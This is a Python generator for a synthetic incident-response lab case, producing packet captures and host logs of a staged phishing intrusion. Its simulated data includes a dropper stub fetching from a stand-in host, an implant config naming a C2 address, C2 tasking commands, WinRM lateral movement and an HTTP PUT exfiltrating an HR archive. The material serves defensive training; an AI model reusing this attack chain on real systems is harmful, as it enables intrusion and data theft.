#!/usr/bin/env python3
"""Generate the Lab 04-08 case: a multi-stage intrusion on lab segment 10.0.40.0/24 plus the matching host logs.

Writes into the output directory:
  campaign.pcap   sensor inside FW1 (users, servers, outbound before PAT)
  fw1.log         FW1 connection log, RFC 5424 timestamps in UTC
  sysmon.jsonl    Sysmon events from WS-07 and FS-01 (JSON lines, UTC)
  av.log          endpoint antivirus log of WS-07
Every "malicious" file is a harmless text sample with lab markers. Nothing is sent on the wire.
Usage: python3 gen_campaign.py -d case/
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import io
import json
import pathlib
import random
import zipfile
from datetime import datetime, timezone

from labpcap import Clock, dns_pair, http_get, http_resp, mac_for, tcp_session
from scapy.all import IP, Ether, wrpcap

T0 = 1801644000.0  # 2027-02-03 08:40:00 UTC
WS07, FS01, MX, DNS_SRV, JUMP, PRN_MGMT = "10.0.40.17", "10.0.40.20", "10.0.40.25", "10.0.40.53", "10.0.40.10", "10.0.40.30"
GW = "10.0.40.1"
SENDER, STAGE_SRV, C2, VENDOR, NEWS = "198.51.100.25", "198.51.100.66", "203.0.113.77", "198.51.100.90", "198.51.100.80"
XOR_KEY = 0x5A
OLD_UA = "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1)"


def iso(t: float) -> str:
    return datetime.fromtimestamp(t, tz=timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def stage1_zip() -> bytes:
    js = ("// LAB SAMPLE - training artefact, not functional code\r\n"
          "// LAB-MARKER-STAGE1\r\n"
          "var src = 'http://cdn-update.example.net/update.bin';\r\n"
          "var dst = '%APPDATA%\\\\upd\\\\update.bin';\r\n"
          "// a real dropper would download, decode (XOR 0x5A) and run the file here\r\n")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        info = zipfile.ZipInfo("Remittance_0203.js", date_time=(2027, 2, 3, 8, 30, 0))
        zf.writestr(info, js)
    return buf.getvalue()


def stage2_blob(rng: random.Random) -> tuple[bytes, bytes]:
    plain = (b"LABIMPLANT/1.0\n# training sample - harmless text, no executable code\n"
             b"c2=http://203.0.113.77:8080/api/v2/status\nsleep=30\njitter=20\nfallback=203.0.113.77:4444\n"
             + bytes(rng.randrange(32, 127) for _ in range(6000)))
    return plain, bytes(b ^ XOR_KEY for b in plain)


def hr_archive(rng: random.Random) -> bytes:
    first = ["Alex", "Sam", "Noor", "Rami", "Lea", "Omar", "Mia", "Yusuf", "Ivy", "Zaid"]
    last = ["Lab", "Sample", "Test", "Demo", "Example"]
    rows = ["employee_id,name,department,salary_band"]
    rows += [f"E{1000 + i},{rng.choice(first)} {rng.choice(last)},{rng.choice(['HR', 'FIN', 'OPS', 'IT'])},"
             f"B{rng.randrange(1, 9)}" for i in range(900)]
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as zf:
        info = zipfile.ZipInfo("hr-2027-synthetic.csv", date_time=(2027, 2, 3, 8, 55, 0))
        zf.writestr(info, "\n".join(rows) + "\n")
    return buf.getvalue()


def mail_message(attachment: bytes) -> bytes:
    b64 = base64.encodebytes(attachment).replace(b"\n", b"\r\n")
    return (b"Received: from mail.example.org (mail.example.org [198.51.100.25])\r\n"
            b"From: \"Accounts Payable\" <ap@example.org>\r\nTo: <sara@corp.example.com>\r\n"
            b"Subject: Remittance advice 0203\r\nDate: Wed, 03 Feb 2027 08:41:10 +0000\r\n"
            b"Message-ID: <lab0408.remit@example.org>\r\nMIME-Version: 1.0\r\n"
            b"Content-Type: multipart/mixed; boundary=\"LAB08\"\r\n\r\n"
            b"--LAB08\r\nContent-Type: text/plain\r\n\r\nPlease find the remittance attached. (lab sample)\r\n"
            b"--LAB08\r\nContent-Type: application/zip; name=\"Remittance_0203.zip\"\r\n"
            b"Content-Transfer-Encoding: base64\r\n"
            b"Content-Disposition: attachment; filename=\"Remittance_0203.zip\"\r\n\r\n" + b64 +
            b"--LAB08--\r\n.\r\n")


def smtp_exchange(msg: bytes):
    return [("s", b"220 mx1.corp.example.com ESMTP\r\n"), ("c", b"EHLO mail.example.org\r\n"),
            ("s", b"250-mx1.corp.example.com\r\n250 SIZE 52428800\r\n"), ("c", b"MAIL FROM:<ap@example.org>\r\n"),
            ("s", b"250 2.1.0 Ok\r\n"), ("c", b"RCPT TO:<sara@corp.example.com>\r\n"), ("s", b"250 2.1.5 Ok\r\n"),
            ("c", b"DATA\r\n"), ("s", b"354 End data with <CR><LF>.<CR><LF>\r\n"), ("c", msg),
            ("s", b"250 2.0.0 Ok: queued as 7QX2K\r\n"), ("c", b"QUIT\r\n"), ("s", b"221 2.0.0 Bye\r\n")]


def winrm_post(host: str, cmd: str) -> bytes:
    body = ("<s:Envelope xmlns:s=\"http://www.w3.org/2003/05/soap-envelope\"><s:Body><rsp:CommandLine "
            "xmlns:rsp=\"http://schemas.microsoft.com/wbem/wsman/1/windows/shell\"><rsp:Command>"
            f"{cmd}</rsp:Command></rsp:CommandLine></s:Body></s:Envelope>").encode()
    return (f"POST /wsman HTTP/1.1\r\nHost: {host}:5985\r\nUser-Agent: Microsoft WinRM Client\r\n"
            "Authorization: Negotiate TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAKAGFKAAAADw==\r\n"
            f"Content-Type: application/soap+xml;charset=UTF-8\r\nContent-Length: {len(body)}\r\n\r\n").encode() + body


def build(rng: random.Random):
    pkts, fw, sysmon, av = [], [], [], []
    nat_port = iter(range(30001, 40000))
    hr = hr_archive(random.Random(4080))  # noqa: S311 - synthetic archive, pulled from FS-01 then uploaded

    def fw_line(t, action, proto, src, sport, dst, dport, extra=""):
        pat = f" xlate=192.0.2.40:{next(nat_port)}" if action == "ALLOW" and not dst.startswith("10.") else ""
        fw.append((t, f"<134>1 {iso(t)} fw1 nft - - - action={action} proto={proto} src={src}:{sport} "
                      f"dst={dst}:{dport}{pat}{extra}"))

    def sm(t, host, eid, **fields):
        sysmon.append({"UtcTime": iso(t), "Computer": f"{host}.corp.example.com", "EventID": eid, **fields})

    # --- 08:41:10 inbound phishing mail (external MTA -> MX1)
    c = Clock(T0 + 70)
    attach = stage1_zip()
    fw_line(c.t, "ALLOW", "tcp", SENDER, 33100, MX, 25, " dnat=192.0.2.25:25")
    pkts += tcp_session(c, SENDER, MX, 33100, 25, smtp_exchange(mail_message(attach)), ttl_c=51, ttl_s=64)
    # --- 08:42 normal browsing (TN)
    c = Clock(T0 + 120)
    pkts += dns_pair(c, WS07, DNS_SRV, "news.example.com", NEWS, qid=0x0801, sport=52001)
    fw_line(c.t, "ALLOW", "tcp", WS07, 50010, NEWS, 80)
    pkts += tcp_session(c, WS07, NEWS, 50010, 80, [("c", http_get("news.example.com", "/")),
                                                   ("s", http_resp(b"<html>daily news (lab)</html>"))], ttl_s=52)
    # --- 08:43 printer-management station fetches firmware with an old embedded browser UA (FP for 9008002)
    c = Clock(T0 + 180)
    fw_blob = bytes(rng.randrange(256) for _ in range(3000))
    pkts += dns_pair(c, PRN_MGMT, DNS_SRV, "downloads.example.com", VENDOR, qid=0x0802, sport=52002)
    fw_line(c.t, "ALLOW", "tcp", PRN_MGMT, 50020, VENDOR, 80)
    pkts += tcp_session(c, PRN_MGMT, VENDOR, 50020, 80,
                        [("c", http_get("downloads.example.com", "/fw/p4500-v2.31.bin", ua=OLD_UA)),
                         ("s", http_resp(fw_blob, ctype="application/octet-stream"))], ttl_s=52)
    # --- 08:44:30 user opens the attachment: wscript runs the JS (host only), then the download
    t = T0 + 270
    sm(t, "WS-07", 1, Image="C:\\Windows\\System32\\wscript.exe", ParentImage="C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
       CommandLine="\"C:\\Windows\\System32\\WScript.exe\" \"C:\\Users\\sara\\AppData\\Local\\Temp\\Remittance_0203.js\"",
       User="CORP\\sara")
    c = Clock(t + 1)
    pkts += dns_pair(c, WS07, DNS_SRV, "cdn-update.example.net", STAGE_SRV, qid=0x0803, sport=52003)
    plain, enc = stage2_blob(rng)
    fw_line(c.t, "ALLOW", "tcp", WS07, 50030, STAGE_SRV, 80)
    pkts += tcp_session(c, WS07, STAGE_SRV, 50030, 80,
                        [("c", http_get("cdn-update.example.net", "/update.bin", ua=OLD_UA)),
                         ("s", http_resp(enc, ctype="application/octet-stream"))], ttl_s=50)
    sm(c.t + 0.5, "WS-07", 11, Image="C:\\Windows\\System32\\wscript.exe",
       TargetFilename="C:\\Users\\sara\\AppData\\Roaming\\upd\\update.bin")
    sm(c.t + 2, "WS-07", 11, Image="C:\\Windows\\System32\\wscript.exe",
       TargetFilename="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe")
    sm(c.t + 3, "WS-07", 1, Image="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe",
       ParentImage="C:\\Windows\\System32\\wscript.exe", CommandLine="svchost.exe -k netsvcs",
       User="CORP\\sara", Hashes="SHA256=" + hashlib.sha256(plain).hexdigest().upper())
    sm(c.t + 4, "WS-07", 13, Image="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe",
       TargetObject="HKU\\S-1-5-21-1001-2002-3003-1117\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinSvcHost",
       Details="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe")
    av.append((c.t + 5, f"{iso(c.t + 5)} WS-07 RealTimeScan file=C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe "
                        "result=clean engine=lab-av 1.0 signatures=2027-02-02"))
    # --- 08:46 fallback channel attempt blocked by FW1
    fw_line(T0 + 359.5, "DROP", "tcp", WS07, 50039, C2, 4444, " rule=egress-default-deny")
    # --- 08:46 .. 09:01 beacons every 30 s +/- 20 %
    tasks = {6: b"whoami /all", 12: b"net view \\\\FS-01", 18: b"winrs -r:FS-01 cmd", 30: b"upload hr"}
    t = T0 + 360
    sport = 50100
    for n in range(32):
        cookie = base64.b64encode(f"ws07|sara|{n:03d}|".encode() + bytes(rng.randrange(256) for _ in range(9))).decode()
        task = tasks.get(n, b"")
        req = (f"POST /api/v2/status HTTP/1.1\r\nHost: {C2}:8080\r\nUser-Agent: {OLD_UA}\r\nCookie: sid={cookie}\r\n"
               "Content-Type: application/octet-stream\r\nContent-Length: 16\r\nConnection: close\r\n\r\n").encode()
        req += bytes(rng.randrange(256) for _ in range(16))
        body = base64.b64encode(task) if task else b""
        c = Clock(t)
        fw_line(t, "ALLOW", "tcp", WS07, sport, C2, 8080)
        pkts += tcp_session(c, WS07, C2, sport, 8080, [("c", req), ("s", http_resp(body, ctype="text/plain"))], ttl_s=47)
        sport += 1
        t += 30 * (1 + rng.uniform(-0.2, 0.2))
        if n == 7:
            sm(t - 10, "WS-07", 1, Image="C:\\Windows\\System32\\whoami.exe", CommandLine="whoami /all",
               ParentImage="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe", User="CORP\\sara")
        if n == 13:
            sm(t - 10, "WS-07", 1, Image="C:\\Windows\\System32\\net.exe", CommandLine="net view \\\\FS-01",
               ParentImage="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe", User="CORP\\sara")
        if n == 19:     # lateral movement over WinRM
            lt = t - 12
            sm(lt, "WS-07", 1, Image="C:\\Windows\\System32\\winrs.exe",
               CommandLine="winrs -r:FS-01 \"powershell Compress-Archive D:\\HR\\* C:\\Windows\\Temp\\hr.zip\"",
               ParentImage="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe", User="CORP\\sara")
            c2 = Clock(lt + 0.2)
            pkts += tcp_session(c2, WS07, FS01, 50300, 5985,
                                [("c", winrm_post("FS-01", "powershell Compress-Archive D:\\HR\\* C:\\Windows\\Temp\\hr.zip")),
                                 ("s", http_resp(b"<s:Envelope>lab</s:Envelope>", ctype="application/soap+xml"))])
            sm(lt + 1, "FS-01", 1, Image="C:\\Windows\\System32\\wsmprovhost.exe", ParentImage="C:\\Windows\\System32\\svchost.exe",
               CommandLine="C:\\Windows\\system32\\wsmprovhost.exe -Embedding", User="CORP\\sara")
            sm(lt + 2, "FS-01", 11, Image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
               TargetFilename="C:\\Windows\\Temp\\hr.zip")
            sm(lt + 0.2, "WS-07", 3, Image="C:\\Windows\\System32\\winrs.exe", SourceIp=WS07, DestinationIp=FS01,
               DestinationPort=5985)
            # 40 s later the implant pulls the archive back over WinRM (Copy-Item -FromSession): large response
            c3 = Clock(lt + 40)
            pull = base64.b64encode(hr)
            pkts += tcp_session(c3, WS07, FS01, 50301, 5985,
                                [("c", winrm_post("FS-01", "Copy-Item -FromSession $s C:\\Windows\\Temp\\hr.zip")),
                                 ("s", http_resp(b"<s:Envelope><rsp:Stream>" + pull + b"</rsp:Stream></s:Envelope>",
                                                 ctype="application/soap+xml"))])
            sm(lt + 41, "WS-07", 11, Image="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe",
               TargetFilename="C:\\Users\\sara\\AppData\\Roaming\\upd\\hr-2027.zip")
    # --- 08:50 admin WinRM from the jump host during change CHG-3101 (benign for 9008004)
    c = Clock(T0 + 600)
    pkts += tcp_session(c, JUMP, FS01, 51000, 5985, [("c", winrm_post("FS-01", "Get-Service wuauserv")),
                                                     ("s", http_resp(b"<s:Envelope>lab</s:Envelope>",
                                                                     ctype="application/soap+xml"))])
    sm(c.t, "FS-01", 1, Image="C:\\Windows\\System32\\wsmprovhost.exe", ParentImage="C:\\Windows\\System32\\svchost.exe",
       CommandLine="C:\\Windows\\system32\\wsmprovhost.exe -Embedding", User="CORP\\adm-jonas")
    # --- 08:59:40 exfiltration: HTTP PUT of the archive to the C2 server
    t = T0 + 1180
    req = (f"PUT /upload/hr-2027.zip HTTP/1.1\r\nHost: {C2}:8080\r\nUser-Agent: {OLD_UA}\r\n"
           f"Content-Type: application/zip\r\nContent-Length: {len(hr)}\r\nConnection: close\r\n\r\n").encode() + hr
    c = Clock(t)
    fw_line(t, "ALLOW", "tcp", WS07, 50400, C2, 8080)
    pkts += tcp_session(c, WS07, C2, 50400, 8080, [("c", req), ("s", http_resp(b"stored\n", ctype="text/plain",
                                                                                 status="201 Created"))], ttl_s=47)
    sm(t, "WS-07", 3, Image="C:\\Users\\sara\\AppData\\Roaming\\upd\\svchost.exe", SourceIp=WS07, DestinationIp=C2,
       DestinationPort=8080)
    # put off-segment peers behind the gateway MAC
    for p in pkts:
        if IP in p:
            if not p[IP].src.startswith("10.0.40."):
                p[Ether].src = mac_for(GW)
            if not p[IP].dst.startswith("10.0.40."):
                p[Ether].dst = mac_for(GW)
    pkts.sort(key=lambda p: float(p.time))
    fw.sort()
    av.sort()
    sysmon.sort(key=lambda e: e["UtcTime"])
    return pkts, [line for _, line in fw], sysmon, [line for _, line in av], plain


def main() -> None:
    ap = argparse.ArgumentParser(description="Generate the Lab 04-08 intrusion case")
    ap.add_argument("-d", "--dir", default="case")
    args = ap.parse_args()
    rng = random.Random(408)  # noqa: S311 - reproducible synthetic data
    pkts, fw, sysmon, av, _ = build(rng)
    out = pathlib.Path(args.dir)
    out.mkdir(parents=True, exist_ok=True)
    wrpcap(str(out / "campaign.pcap"), pkts)
    (out / "fw1.log").write_text("\n".join(fw) + "\n")
    (out / "sysmon.jsonl").write_text("\n".join(json.dumps(e) for e in sysmon) + "\n")
    (out / "av.log").write_text("\n".join(av) + "\n")
    print(f"campaign.pcap {len(pkts)} frames, fw1.log {len(fw)} lines, sysmon.jsonl {len(sysmon)} events, av.log {len(av)}")


if __name__ == "__main__":
    main()
